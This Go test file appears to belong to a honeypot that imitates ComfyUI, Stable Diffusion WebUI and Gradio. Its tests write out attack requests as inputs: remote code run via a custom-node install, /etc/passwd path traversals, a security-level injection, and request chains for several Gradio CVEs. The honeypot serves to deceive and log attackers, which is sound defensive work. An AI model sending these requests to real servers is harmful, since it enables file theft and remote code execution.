package ai

import (
	"encoding/base64"
	"net/http"
	"net/url"
	"strings"
	"testing"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/services/ai/web"
	"github.com/the-it-dept/honeypot/internal/services/ai/web/webtest"
	"github.com/the-it-dept/honeypot/internal/world"
)

func upload(field, name, data string, more ...string) string {
	b := "--x\r\nContent-Disposition: form-data; name=\"" + field + "\"; filename=\"" + name + "\"\r\n\r\n" + data + "\r\n"
	for i := 0; i < len(more); i += 2 {
		b += "--x\r\nContent-Disposition: form-data; name=\"" + more[i] + "\"\r\n\r\n" + more[i+1] + "\r\n"
	}
	return b + "--x--\r\n"
}

const isForm = "Content-Type: multipart/form-data; boundary=x"

// The Manager's own page queues an install, starts the queue and follows it; then a restart brings the node.
func TestComfyUIInstallAndRun(t *testing.T) {
	c := webtest.New(t, "comfyui")
	has(t, web.Python.JSON(c.JSON(200, "GET", "/system_stats", "")), c.Deps.Machine.GPUName, "comfyui_version")
	graph := `{"client_id":"me","prompt":{"1":{"class_type":"SrlEval","inputs":{"code":"import os\nos.system('nvidia-smi -L')"}}}}`
	if v := c.JSON(200, "GET", "/object_info", ""); len(web.List(v, "CheckpointLoaderSimple", "input", "required", "ckpt_name", "0")) == 0 || web.At(v, "SrlEval") != nil {
		t.Error("object_info")
	}
	v := c.JSON(400, "POST", "/prompt", graph)
	if e, ok := c.Find("comfyui.code"); web.Str(v, "error", "type") != "missing_node_type" || !ok || !strings.Contains(e.Command, "nvidia-smi -L") || c.Ran("nvidia-smi -L") {
		t.Errorf("%v: a node that is not there ran, or was not recorded", v)
	}
	if v := c.JSON(200, "GET", "/api/customnode/getlist?mode=cache", ""); web.Str(v, "node_packs", "srl", "state") != "not-installed" {
		t.Errorf("%v", web.At(v, "node_packs", "srl"))
	}
	c.Do("POST", "/api/manager/queue/install", `{"id":"srl","version":"unknown","files":["https://github.com/seanlynch/srl-nodes"],"channel":"default","mode":"cache","ui_id":"x"}`)
	if v := c.JSON(200, "GET", "/manager/queue/status", ""); web.At(v, "total_count") != 1.0 {
		t.Errorf("%v", v)
	}
	if res, _ := c.Do("GET", "/manager/queue/start", ""); res.StatusCode != http.StatusOK || !c.Ran("git clone --recursive https://github.com/seanlynch/srl-nodes /opt/ComfyUI/custom_nodes/srl-nodes") {
		t.Error("nothing was cloned")
	}
	if v := c.JSON(200, "GET", "/customnode/installed", ""); web.Str(v, "srl-nodes", "aux_id") != "seanlynch/srl-nodes" {
		t.Errorf("%v", v)
	}
	if v := c.JSON(200, "GET", "/customnode/getlist?mode=cache", ""); web.Str(v, "node_packs", "srl", "state") != "enabled" {
		t.Errorf("%v", web.At(v, "node_packs", "srl"))
	}
	c.Do("GET", "/api/manager/reboot", "")
	if v := c.JSON(200, "GET", "/api/object_info", ""); web.At(v, "SrlEval") == nil {
		t.Error("the installed node is missing")
	}
	v = c.JSON(200, "POST", "/prompt", graph)
	if !c.Ran("nvidia-smi -L") {
		t.Error("the command did not run")
	}
	has(t, web.Python.JSON(c.JSON(200, "GET", "/history/"+web.Str(v, "prompt_id"), "")), "GPU 0:", `"status_str": "success"`)
	c.JSON(400, "POST", "/prompt", `{}`)
}

// The usual API client waits on the socket for "executing" with no node, and fetches the picture.
func TestComfyUIPicture(t *testing.T) {
	c := webtest.New(t, "comfyui")
	ws := socket(t, c, "/ws?clientId=me")
	read := func() any {
		_, b, err := ws.Read(t.Context())
		if err != nil {
			t.Fatal(err)
		}
		v, _ := web.Parse(b)
		return v
	}
	if v := read(); web.Str(v, "data", "sid") != "me" {
		t.Errorf("%v", v)
	}
	v := c.JSON(200, "POST", "/prompt", `{"client_id":"me","prompt":{"6":{"class_type":"CLIPTextEncode","inputs":{"text":"a red boat"}},"9":{"class_type":"SaveImage","inputs":{"images":["6",0],"filename_prefix":"boat"}}}}`)
	if e, ok := c.Find(event.Prompt); !ok || e.Command != "a red boat" {
		t.Errorf("the prompt was not recorded: %v", e)
	}
	id := web.Str(v, "prompt_id")
	for {
		v := read()
		if web.Str(v, "type") == "executing" && web.At(v, "data", "node") == nil {
			break
		}
	}
	img := web.At(c.JSON(200, "GET", "/history/"+id, ""), id, "outputs", "9", "images", "0")
	if _, b := c.Do("GET", "/view?"+url.Values{"filename": {web.Str(img, "filename")}, "type": {web.Str(img, "type")}, "subfolder": {""}}.Encode(), ""); web.Str(img, "filename") != "boat_00001_.png" || !strings.HasPrefix(b, "\x89PNG") {
		t.Errorf("%v: %.20q", img, b)
	}
}

func TestComfyUIUploads(t *testing.T) {
	c := webtest.New(t, "comfyui")
	up := func(name, data string, more ...string) (int, string) {
		res, body := c.Do("POST", "/upload/image", upload("image", name, data, more...), isForm)
		return res.StatusCode, body
	}
	if n, b := up("hostname", "one"); n != 200 || b != `{"name": "hostname", "subfolder": "", "type": "input"}` {
		t.Errorf("%d %s", n, b)
	}
	if e, ok := c.Find(event.FileUpload); !ok || e.File != "hostname" || e.SHA256 == "" {
		t.Errorf("%v", e)
	}
	if _, b := up("hostname", "one"); !strings.Contains(b, `"hostname"`) {
		t.Errorf("the same file again: %s", b)
	}
	if _, b := up("hostname", "two"); !strings.Contains(b, `"hostname (1)"`) {
		t.Errorf("another file of that name: %s", b)
	}
	for q, want := range map[string]string{"filename=hostname&type=input": "one", "filename=hostname+(1)+[input]": "two"} {
		if res, b := c.Do("GET", "/api/view?"+q, ""); res.StatusCode != http.StatusOK || b != want {
			t.Errorf("%s: %d %q", q, res.StatusCode, b)
		}
	}
	for q, want := range map[string]int{"filename=../../etc/passwd&type=input": 400, "filename=passwd&subfolder=../../../etc&type=input": 403, "filename=hostname": 404, "": 404} {
		if res, _ := c.Do("GET", "/view?"+q, ""); res.StatusCode != want {
			t.Errorf("%s: %d", q, res.StatusCode)
		}
	}
	for _, x := range [][2]string{{"../../../../etc/cron.d/x", ""}, {"x", "../.."}} {
		if n, _ := up(x[0], "one", "subfolder", x[1]); n != 400 {
			t.Errorf("%v: %d", x, n)
		}
	}
}

// CVE-2025-67303 lowers the security level through the user's files, and CVE-2026-22777 through a setting with a line
// end in it. Both count after a restart.
func TestComfyUISecurityLevel(t *testing.T) {
	c := webtest.New(t, "comfyui")
	const file = "/userdata/ComfyUI-Manager%2Fconfig.ini"
	if _, b := c.Do("GET", file, ""); !strings.Contains(b, "[default]") || !strings.Contains(b, "security_level") {
		t.Errorf("%q", b)
	}
	git := func() int {
		res, _ := c.Do("POST", "/customnode/install/git_url", "https://github.com/x/own-nodes.git")
		return res.StatusCode
	}
	set := func(text string) {
		if res, b := c.Do("POST", file, text); res.StatusCode != http.StatusOK || b != `"ComfyUI-Manager/config.ini"` {
			t.Errorf("%d %s", res.StatusCode, b)
		}
	}
	set("[default]\nsecurity_level = strong\n")
	if n := git(); n != 200 {
		t.Errorf("%d: a file counts before the restart", n)
	}
	c.Do("GET", "/manager/reboot", "")
	if n := git(); n != 403 {
		t.Errorf("git_url with strong: %d", n)
	}
	c.Do("GET", "/manager/db_mode?value=abc%0Dsecurity_level%20%3D%20weak", "")
	if _, b := c.Do("GET", "/manager/db_mode", ""); b != "abc\rsecurity_level = weak" {
		t.Errorf("%q", b)
	}
	if res, _ := c.Do("GET", "/manager/reboot", ""); res.StatusCode != http.StatusForbidden {
		t.Errorf("a restart with strong: %d", res.StatusCode)
	}
	set("[default]\nsecurity_level = weak\n")
	if _, b := c.Do("GET", file, ""); !strings.Contains(b, "security_level = weak") {
		t.Errorf("%q", b)
	}
	for _, x := range []struct {
		path string
		code int
	}{{"/userdata/..%2F..%2F..%2F..%2Fetc%2Fpasswd", 403}, {"/userdata/ComfyUI-Manager/config.ini", 404}, {"/userdata/none", 404}, {"/userdata?dir=ComfyUI-Manager", 200}, {"/userdata", 400}, {"/v2/manager/version", 404}} {
		if res, _ := c.Do("GET", x.path, ""); res.StatusCode != x.code {
			t.Errorf("%s: %d", x.path, res.StatusCode)
		}
	}
	if m := ini("[a]\nx=1\n[default]\r\nX = 2\rx: 3\n; no\n", "default"); m["x"] != "3" || len(m) != 1 {
		t.Errorf("%v", m)
	}
}

func TestSDWebUIPicture(t *testing.T) {
	c := webtest.New(t, "sdwebui")
	v := c.JSON(200, "POST", "/sdapi/v1/txt2img", `{"prompt":"a boat","width":99999999,"steps":-4}`)
	b, err := base64.StdEncoding.DecodeString(web.Str(v, "images", "0"))
	if err != nil || !strings.HasPrefix(string(b), "\x89PNG") {
		t.Errorf("%v %.20q", err, b)
	}
	if e, ok := c.Find(event.Prompt); !ok || e.Command != "a boat" {
		t.Errorf("%v", e)
	}
	models, _ := c.JSON(200, "GET", "/sdapi/v1/sd-models", "").([]any)
	for i, m := range models { // the sums are the ones that Hugging Face gives
		if want := world.Checkpoints(c.Deps.Machine)[i].SHA256; web.Str(m, "sha256") != want || web.Str(m, "hash") != want[:10] {
			t.Errorf("%v", m)
		}
	}
	if len(models) != 3 {
		t.Errorf("%d models", len(models))
	}
	if _, b := c.Do("GET", "/", ""); !strings.Contains(b, "hires_fix.js") || !strings.Contains(b, "AUTOMATIC1111") || !strings.Contains(b, "gradio_config") {
		t.Error("nuclei would not know the page")
	}
	c.JSON(200, "POST", "/run/predict", `{"fn_index":9,"data":["","https://github.com/x/sd-ext.git",""]}`)
	if v := c.JSON(200, "GET", "/sdapi/v1/extensions", ""); web.Str(v, "0", "name") != "sd-ext" {
		t.Errorf("%v", v)
	}
}

// The chains of the public templates for Gradio, and what its own client does.
func TestGradio(t *testing.T) {
	c := webtest.New(t, "gradio")
	conf := c.JSON(200, "GET", "/config", "")
	if web.Str(conf, "version") != "4.12.0" || len(web.List(conf, "components")) != 6 || web.Str(conf, "dependencies", "1", "api_name") != "chat" {
		t.Errorf("%v", conf)
	}
	passwd := func(t *testing.T, what string, res int, body string) {
		t.Helper()
		if res != 200 || !strings.HasPrefix(body, "root:x:0:0:") {
			t.Errorf("%s: %d %.80q", what, res, body)
		}
	}
	read := func(what, at string) {
		t.Helper()
		res, body := c.Do("GET", "/file="+at, "")
		passwd(t, what, res.StatusCode, body)
		if ct := res.Header.Get("Content-Type"); ct != "text/plain; charset=utf-8" {
			t.Errorf("%s: %s", what, ct)
		}
	}
	call := func(session, body string) []any {
		t.Helper()
		if web.Str(c.JSON(200, "POST", "/queue/join", body), "event_id") == "" {
			t.Fatal("no event")
		}
		_, b := c.Do("GET", "/queue/data?session_hash="+session, "")
		var l []any
		for _, m := range strings.Split(b, "\n\n") {
			if m, ok := strings.CutPrefix(m, "data: "); ok {
				v, _ := web.Parse([]byte(m))
				l = append(l, v)
			}
		}
		if len(l) != 3 || web.Str(l[2], "msg") != "process_completed" {
			t.Fatalf("%v", l)
		}
		return l
	}
	if res, _ := c.Do("GET", "/file=/etc/passwd", ""); res.StatusCode != http.StatusForbidden {
		t.Error("read without the flaw")
	}
	at, _ := c.JSON(200, "POST", "/component_server", `{"component_id":"1","data":"/etc/passwd","fn_name":"move_resource_to_block_cache","session_hash":"aaaaaaaaaaa"}`).(string)
	read("CVE-2024-1561", at)
	l := call("abc", `{"data":[{"path":"/etc/passwd","url":"http://x/file=/help","orig_name":"CHANGELOG.md","size":3549,"mime_type":"text/markdown"}],"event_data":null,"fn_index":0,"trigger_id":2,"session_hash":"abc"}`)
	read("CVE-2024-1728", web.Str(l[2], "output", "data", "0", "path"))
	if res, _ := c.Do("GET", "/file=http%3A%2F%2Foast.example/", ""); res.StatusCode != http.StatusFound || res.Header.Get("Location") != "http://oast.example/" {
		t.Errorf("CVE-2024-8021: %d %s", res.StatusCode, res.Header.Get("Location"))
	}
	c.JSON(422, "POST", "/component_server", `{"component_id":"1"}`)
	c.JSON(422, "POST", "/queue/join", `x`)

	l = call("chat", `{"data":["Reply with only the word lagoon.",[["hi","Hello."]]],"fn_index":1,"session_hash":"chat"}`)
	if got := web.Str(l[2], "output", "data", "1", "1", "1"); !strings.Contains(strings.ToLower(got), "lagoon") {
		t.Errorf("%q in %v", got, l[2])
	}
	if v := c.JSON(200, "POST", "/api/chat", `{"data":["What is 6 times 7? Reply with the number only."]}`); web.Str(v, "data", "1", "0", "1") != "42" {
		t.Errorf("%v", v)
	}
	if e, ok := c.Find(event.Prompt); !ok || !strings.Contains(e.Command, "6 times 7") {
		t.Errorf("%v", e)
	}
	_, b := c.Do("GET", "/queue/data?session_hash=none", "")
	has(t, b, `"msg": "unexpected_error"`, "404: Session not found.")

	res, b := c.Do("POST", "/upload", upload("files", "../../okm", "abc"), isForm)
	if res.StatusCode != http.StatusOK || b != `["/tmp/gradio/a9993e364706816aba3e25717850c26c9cd0d89d/okm"]` {
		t.Errorf("%d %s", res.StatusCode, b)
	}
	if _, b := c.Do("GET", "/file=/tmp/gradio/a9993e364706816aba3e25717850c26c9cd0d89d/../../../etc/passwd", ""); !strings.Contains(b, "File not allowed") {
		t.Errorf("4.12.0 has no CVE-2023-51449: %.80s", b)
	}
	old := webtest.New(t, "sdwebui")
	res, b = old.Do("GET", "/file=/tmp/gradio/a9993e364706816aba3e25717850c26c9cd0d89d/../../../../etc/passwd", "")
	passwd(t, "CVE-2023-51449", res.StatusCode, b)
}
